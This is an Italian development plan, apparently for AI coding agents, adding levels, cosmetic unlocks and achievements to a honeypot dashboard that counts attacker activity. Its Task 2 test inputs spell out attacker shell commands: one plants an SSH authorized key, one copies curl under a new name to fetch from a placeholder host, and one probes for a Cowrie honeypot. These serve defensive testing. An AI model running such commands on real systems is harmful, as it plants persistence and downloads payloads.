# Più livelli, achievement e sblocchi — piano

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Dare di nuovo qualcosa da inseguire oltre il livello 10: gradi fino al 30, uno sblocco estetico per livello dall'11 al 30, 20 achievement nuovi di cui 3 segreti.

**Architecture:** Le definizioni (gradi, sblocchi, achievement) restano tabelle in `brain/game.go`. I contatori nuovi crescono negli handler che già vedono il dato (`bestCommand`, `keysIn`, `aiProbe`). La dashboard (`brain/public/index.html`) applica i nuovi sblocchi con gli stessi pulsanti, più una tabella di palette per il globo e classi CSS su `body` per gli effetti.

**Tech Stack:** Go (stdlib), un file HTML con JS e CSS inline, three.js da CDN.

**Spec:** `docs/superpowers/specs/2026-12-16-progressione-design.md`

## Global Constraints

- Sblocchi solo estetici: nessuna funzione di difesa dietro un livello.
- Un achievement scatta solo con eventi reali degli attaccanti.
- Ogni achievement vale `achXP` (150), come oggi.
- Curva degli XP invariata: `levelStart(l) = 100*(l-1)*l`.
- Gli effetti animati rispettano `STILL` (riduci movimento) e `document.hidden`.
- Testi dell'interfaccia in inglese, come il resto della dashboard.
- I commit, le PR e i commenti nel codice sono in inglese.
- I test usano IP RFC 5737 (198.51.100.x, 203.0.113.x).
- `cd brain && go vet ./... && go test ./...` deve passare.

## Review Focus

1. Stato salvato senza i campi nuovi (il JSON di oggi sul server): la mappa e i contatori devono partire da zero senza panic. Test in Task 1.
2. Un segreto non sbloccato non deve mai esporre nome o descrizione in `gameView`, nemmeno nel campo `progress`/`target` che li lascerebbe indovinare. Test in Task 1.
3. Gli stessi comandi ripetuti non devono gonfiare "Fooled you": conta un bot (IP), una volta sola. Test in Task 2.
4. `gapIPs` non deve ricalcolarsi a ogni evento: al massimo ogni 10 minuti. Test in Task 2.
5. Preferenze salvate nel browser con un id che non esiste più o non ancora posseduto: si torna al default senza errori. Controllo a mano in Task 3.

---

### Task 1: Tabelle di gradi, sblocchi e achievement

**Files:**
- Modify: `brain/game.go`
- Test: `brain/game_test.go` (nuovo)

**Interfaces:**
- Produces:
  - in `Game`, i campi `HPChecks`, `SeenThrough`, `Keys`, `Aliases`, `AIProbes`, `MaxCmdsIP int` con tag json `hpChecks`, `seenThrough`, `keys`, `aliases`, `aiProbes`, `maxCmdsIP`;
  - in `Game`, i campi non salvati `gapIPs int` e `gapAt time.Time`;
  - `achDef.Secret bool`;
  - `unlockDef.Extra string` (`json:"extra,omitempty"`), il colore secondario delle skin del globo.

- [ ] **Step 1: Scrivi i test**

In `game_test.go`:
- `TestRanksUpTo30`: `rankOf(20)=="Daemon Warden"`, `rankOf(25)=="Neural Sentinel"`, `rankOf(30)=="Zero-Day Oracle"`, `rankOf(19)=="Black Ice"`.
- `TestOneUnlockPerLevel`: per ogni livello da 11 a 30 c'è esattamente un `unlockDef` con quel `Lv`; tutti gli id sono unici; ogni tema ha `Color` non vuoto.
- `TestAchievementsUnique`: 43 achievement, id unici. Ci sono `ghost_shell`, `eternal_sleep` e `bestiary_master`, e sono tutti e tre `Secret`.
- `TestSecretHiddenInView`: con `testBrain`, `gameView()["achievements"]` riporta per `ghost_shell` `name=="???"`, `desc=="???"` e nessuna chiave `progress` o `target`. Poi imposti `g.MaxCmdsIP=100`, chiami `checkAchievements()` e il nome diventa "Ghost in the shell".
- `TestOldStateLoads`: `json.Unmarshal` di `{"xp":10098,"unlocked":{"explorer":"2026-12-01"}}` in un `Game`, poi `init()` e `checkAchievements` con quello stato nel brain: nessun panic, `levelOf(10098)==10`.
- `TestNewTiersFire`: `g.Bans=5000` → `glacier` sbloccato; `g.Seen` con 60 paesi → `cartographer`; `g.MaxTrap=72*3600` → `eternal_sleep`.

- [ ] **Step 2: Lancia i test e guardali fallire**

Run: `cd brain && go test -run 'Ranks|OneUnlock|Achievements|Secret|OldState|NewTiers' .`
Expected: FAIL (`rankOf(20)` dà "Black Ice", mancano gli sblocchi).

- [ ] **Step 3: Scrivi le tabelle in `brain/game.go`**

Copia i valori esatti dallo spec: gradi 20/25/30, i 20 sblocchi con livello, tipo, nome e colore, i 20 achievement con id, nome e condizione.
- `Desc` in inglese, sul modello di quelle esistenti (per esempio "10 commands looking for a honeypot").
- Le skin del globo mettono in `Color` il colore dei punti e in `Extra` quello del reticolo:
  - `nightlights` `#ffb347`/`#3a2a14`;
  - `radar` `#39ff88`/`#0f3d22`;
  - `thermal` `#ff4a1f`/`#5a1408`;
  - `blueprint` `#e8f6ff`/`#1e5bd8`.
- Id degli effetti e dei suoni: `sonar`, `scan`, `rain`, `frost`, `split`, `bass`, `grid`, `typewriter`, `bloom`.
- `kindLabel` non cambia.
- `Prog` dei nuovi:

| id | progresso |
|---|---|
| `paranoid` | `HPChecks` |
| `seen_through` | `SeenThrough` |
| `key_keeper`, `keyring` | `Keys` |
| `masquerade` | `Aliases` |
| `ai_hunters` | `AIProbes` |
| `passport` | `gapIPs` |
| `cartographer`, `atlas` | `len(Seen)` |
| `glacier`, `permafrost` | `Bans` |
| `storyteller` | `Cmds` |
| `time_thief` | `TarpitSec/3600` |
| `iron_will` | `BestStreak` |
| `graveyard` | `Night` |
| `minotaur` | `MaxMaze` |
| `poacher` | `GPU` |
| `ghost_shell` | `MaxCmdsIP` |
| `eternal_sleep` | `flag(MaxTrap>=72h)` |
| `bestiary_master` | `speciesFound` |

- `gameView`: per un segreto non sbloccato metti `name`/`desc` a `"???"` e togli `progress`/`target`, poi aggiungi `"secret": true`. Aggiungi `"extra"` agli sblocchi (viene dal tag json).

- [ ] **Step 4: Lancia i test**

Run: `cd brain && go vet ./... && go test ./...`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add brain/game.go brain/game_test.go
git commit -m "Add ranks to level 30, an unlock per level and 20 achievements"
```

### Task 2: Contatori dagli eventi reali

**Files:**
- Modify: `brain/extras.go` (`Profile`, `bestCommand`), `brain/keys.go` (`keysIn`), `brain/aiprobes.go` (`aiProbe`), `brain/game.go` (`checkAchievements`)
- Test: `brain/game_test.go`

**Interfaces:**
- Consumes: i campi di `Game` del Task 1.
- Produces: `Profile.HPCheckAt int` (`json:"hpCheckAt,omitempty"`): il numero di comandi del profilo al primo controllo honeypot. `0` vuol dire mai.

- [ ] **Step 1: Scrivi i test**

- `TestHoneypotCountersFromShell`:
  - `bestCommand("198.51.100.4", "ls /opt/cowrie", false)` fa `HPChecks==1` e `SeenThrough==0`;
  - altri 5 comandi qualsiasi dallo stesso IP fanno `SeenThrough==1`;
  - altri 10 comandi lasciano `SeenThrough==1`;
  - un secondo controllo dallo stesso IP fa `HPChecks==2` e non fa ripartire il conteggio.
- `TestMaxCmdsPerIP`: 3 comandi da `.4` e 7 da `.5` danno `MaxCmdsIP==7`.
- `TestKeysAndAliasesCount`:
  - `keysIn(ip, "echo <chiave ED di test> >> ~/.ssh/authorized_keys")` fa `Keys==1`. Usa la chiave ed25519 di test che `planted_keys_test.go` già usa;
  - `keysIn(ip, "cp /usr/bin/curl /tmp/cd1; /tmp/cd1 http://203.0.113.9/x")` fa `Aliases==1`.
- `TestAIProbesCount`: `aiProbe("198.51.100.4", "miss", "", "GET /v1/models")` due volte fa `AIProbes==2`.
- `TestGapIPsThrottled`:
  - imposti `b.geo` e la cache RDAP per 2 IP con paesi diversi (come in `country_gap_test.go`), poi `checkAchievements()` fa `gapIPs==2`;
  - aggiungi un terzo IP, chiami di nuovo e resta 2;
  - con `g.gapAt` indietro di 11 minuti diventa 3.

- [ ] **Step 2: Lancia e guardali fallire**

Run: `cd brain && go test -run 'Honeypot|MaxCmds|KeysAndAliases|AIProbesCount|GapIPs' .`
Expected: FAIL (i contatori restano a 0).

- [ ] **Step 3: Aggancia i contatori**

- `bestCommand`:
  - per ogni `hpcheck`: `g.HPChecks++`, e se `p.HPCheckAt==0` allora `p.HPCheckAt=p.Cmds`;
  - dopo `p.Cmds++`: se `p.HPCheckAt>0 && p.Cmds==p.HPCheckAt+5` allora `g.SeenThrough++`;
  - `g.MaxCmdsIP=max(g.MaxCmdsIP,p.Cmds)`.
- `keysIn`: `g.Keys += len(plantedKeys(text))`, `g.Aliases += len(renamedDownloaders(text))`.
- `aiProbe`: `g.AIProbes++` dopo il calcolo della chiave, solo se non è vuota.
- `checkAchievements`: se `time.Since(g.gapAt) >= 10*time.Minute`, ricalcola `g.gapIPs` dalla somma degli `IPs` di `b.countryGaps(ips)`, con `ips` presi dalle chiavi di `b.geo`, poi `g.gapAt=time.Now()`.
- Tutti segnano `b.gameDirty=true`. `bestCommand` e `keysIn` chiamano `checkAchievements` solo se è cambiato un contatore.

- [ ] **Step 4: Lancia i test**

Run: `cd brain && go vet ./... && go test ./...`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add brain/extras.go brain/keys.go brain/aiprobes.go brain/game.go brain/game_test.go
git commit -m "Count honeypot checks, planted keys, renamed downloaders and AI probes for achievements"
```

### Task 3: La dashboard applica i nuovi sblocchi

**Files:**
- Modify: `brain/public/index.html`

**Interfaces:**
- Consumes: da `gameView`, `unlocks[]` con `extra`, e `achievements[]` con `secret`.

- [ ] **Step 1: Globo.** `setSkin(id, u)` legge `u.color` (punti) e `u.extra` (reticolo) quando ci sono:
  - opacità del reticolo `.25`, blending normale;
  - `wire` e `hologlobe` restano come oggi;
  - `applyPrefs` passa l'oggetto sblocco.
- [ ] **Step 2: Effetti continui.** Una classe su `body` per ognuno, `fx-<id>`, accesa da `applyPrefs` quando `on(id)`:
  - `scan`: linee ripetute fisse, opacità bassa;
  - `frost`: `box-shadow` interno bianco-azzurro sui `.box`;
  - `bloom`: `text-shadow` sui numeri grandi già esistenti;
  - `grid`: griglia di sfondo con `animation` lenta, ferma se `STILL`;
  - `rain`: un `<canvas>` fisso dietro i contenuti a `opacity:.06`, aggiornato a ~15 fps, fermo con `STILL` o `document.hidden`, creato solo quando l'effetto è acceso e rimosso quando si spegne.
- [ ] **Step 3: Effetti e suoni legati agli eventi**, in `fx(stage)` e nel punto dove arriva un comando della shell (dove oggi si aggiorna il terminale):
  - `sonar`: ping sinusoidale 1200→900 Hz, 0,25 s, a ogni evento di stadio 1;
  - `bass`: seno 110→45 Hz, 0,4 s, a ogni ban;
  - `split`: classe `hit-split` per 300 ms a ogni ban (`text-shadow` rosso/ciano sfasati);
  - `typewriter`: clic breve con rumore filtrato a ogni comando.
  - Il clic del pulsante di prova riproduce il suono, come fanno oggi `click` e `alarm`.
- [ ] **Step 4: Achievement segreti.** Mostra `???` con un'icona a lucchetto e senza barra se `a.secret && !a.unlocked`. Le icone dei nuovi achievement riusano voci di `IC`. Aggiungi gli alias in `IC`, per esempio `keyring: IC.iron_curtain`.
- [ ] **Step 5: Preferenze.** `P` accetta gli id nuovi. Se un id salvato non esiste o non è posseduto, `applyPrefs` torna al default (già vero per tema e globo; da verificare per gli effetti). Aggiorna la lista `unlocks` dei dati demo (`#demo`) con quella nuova.
- [ ] **Step 6: Verifica nel browser.** Avvia il brain in locale con uno stato di prova al livello 30 (`DataDir` temporanea). Accendi ogni sblocco uno per uno, guarda il globo, la pioggia e la griglia, e controlla la console. Ripeti con "riduci movimento": niente animazioni continue. Ripeti con un `atlas-ice-prefs` salvato che contiene `{"theme":"nope","rain":true}` a livello 1: nessun errore, tema neon, niente pioggia.
- [ ] **Step 7: Commit**

```bash
git add brain/public/index.html
git commit -m "Show the new unlocks, globe skins, effects and secret achievements"
```

### Chiusura

- [ ] README: la sezione sul gioco elenca i gradi nuovi e dice che ogni livello fino al 30 sblocca qualcosa.
- [ ] `cd brain && go vet ./... && go test ./...` e `cd lures && go vet ./... && go test ./...`: PASS.
- [ ] Push del branch, PR verso `main`, attendere la CI. Niente merge, rilascio o aggiornamento del server senza l'ok dell'utente.
